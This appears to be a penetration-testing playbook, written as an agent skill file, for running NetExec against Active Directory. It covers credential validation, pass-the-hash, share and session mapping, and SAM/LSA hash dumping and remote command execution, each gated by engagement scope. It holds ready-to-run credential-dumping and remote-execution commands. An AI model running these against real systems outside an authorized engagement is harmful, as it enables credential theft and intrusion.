---
name: ad-netexec
description: "Validate and use Active Directory credentials with NetExec: authentication checks, share and session mapping, and approved post-authentication actions. Dumping SAM/LSA/NTDS and remote execution are in scope. Triggers: 'netexec', 'nxc', 'crackmapexec', 'credential validation', 'pass the hash', 'smb shares', 'winrm', 'sam dump', 'lsa dump', 'ntds', 'ad-netexec'."
attack: [T1021.002, T1110]
cwe: [CWE-522, CWE-287]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# NetExec Operations

The authentication and lateral-validation workhorse. This playbook covers
credential validation and read-only post-auth mapping; dumps and execution are
separate gates because they change the risk profile immediately.

## Preconditions

- Engagement initialized; target hosts in `scope.txt`
- `engagement-conventions` read
- Credentials from the operator or from approved findings
- Lockout policy known before any spraying (see `cred-bruteforce` Phase 1)
- `kratos-tools` sandbox up

## Phases

### Phase 1 — Validate credentials

```bash
# host level: one PowerShell-safe line
docker exec kratos-tools bash -lc 'nxc smb TARGET -u USER -p PASS -d DOMAIN.LOCAL 2>&1 | tee /workspace/logs/ad-netexec/auth-check.txt'
```

Markers: `[+]` valid, `(Pwn3d!)` local admin. Record per-host auth results and
admin flags. Pass-the-hash is the same check with `-H NTHASH`.

### Phase 2 — Read-only post-auth mapping

```bash
docker exec kratos-tools bash -lc 'nxc smb TARGET -u USER -p PASS -d DOMAIN.LOCAL --shares --sessions --loggedon-users --local-groups 2>&1 | tee /workspace/logs/ad-netexec/mapping.txt'
docker exec kratos-tools bash -lc 'nxc winrm TARGET -u USER -p PASS -d DOMAIN.LOCAL 2>&1 | tee /workspace/logs/ad-netexec/winrm.txt'
docker exec kratos-tools bash -lc 'nxc ldap DC-IP -u USER -p PASS -d DOMAIN.LOCAL --trusted-for-delegation --password-not-required 2>&1 | tee /workspace/logs/ad-netexec/ldap-flags.txt'
```

This feeds `ad-privesc-lateral` with delegation, admin, and session data.

### Phase 3 — Approved dumps (in scope)

Only after in scope + blast radius noted:

```bash
# in scope: SAM/LSA on a Pwn3d host
docker exec kratos-tools bash -lc 'nxc smb TARGET -u ADMIN -p PASS --sam --lsa 2>&1 | tee /workspace/logs/ad-netexec/sam-lsa.txt'
```

Record hashes in the engagement store (gitignored); never in the report body.

### Phase 4 — Approved execution (in scope)

```bash
# in scope: command execution via WMI/WinRM
docker exec kratos-tools bash -lc 'nxc smb TARGET -u ADMIN -p PASS -x "whoami /all" 2>&1 | tee /workspace/logs/ad-netexec/exec.txt'
```

The command must remain a marker (`whoami`, `hostname`, `id`); anything else
routes to the post-exploit playbooks.

## Expected output

- Auth matrix: valid credentials, admin hosts, WinRM reachability
- Share/session/delegation inventory
- Approved dumps and marker execution output (if gates passed)

## Evidence

`evidence/ad-netexec-<target>/`: auth results, mapping output, and README.
Hashes go to `logs/` (gitignored), referenced but not printed.

## PoC

**Validation + marker execution:**

- One valid authentication per credential (proven, then stopped)
- `whoami` / `hostname` output from an approved execution
- No dumps unless the gate is passed

Marker first: prove it, record it, continue as the finding and scope require.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| SAM/LSA/NTDS dumping | this playbook, in-scope phase | in scope + blast radius noted |
| Remote command execution beyond markers | `net-reverse-shells` / post-exploit | in scope + blast radius noted |
| Password spraying with found users | `cred-bruteforce` | in scope + blast radius noted + policy check |
| Share content access | `ad-recon-enum` share path | in scope + blast radius noted |

## Next phase

- → `ad-privesc-lateral` with the mapping data
- → `ad-kerberos` for ticket attacks
- → `report-generation`

## Definition of done

- [ ] Auth validated per account, share/session map recorded, approved dump/execution evidenced with a marker.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- SAM/LSA/NTDS dumps and remote execution are state-changing; in-scope hosts only with blast radius and rollback; no bulk credential reuse.

## References

- NetExec: https://www.netexec.wiki/
- Impacket: https://github.com/fortra/impacket
- red-book Active Directory (further reading, not copied): https://red.infiltr8.io/redbook/ad/
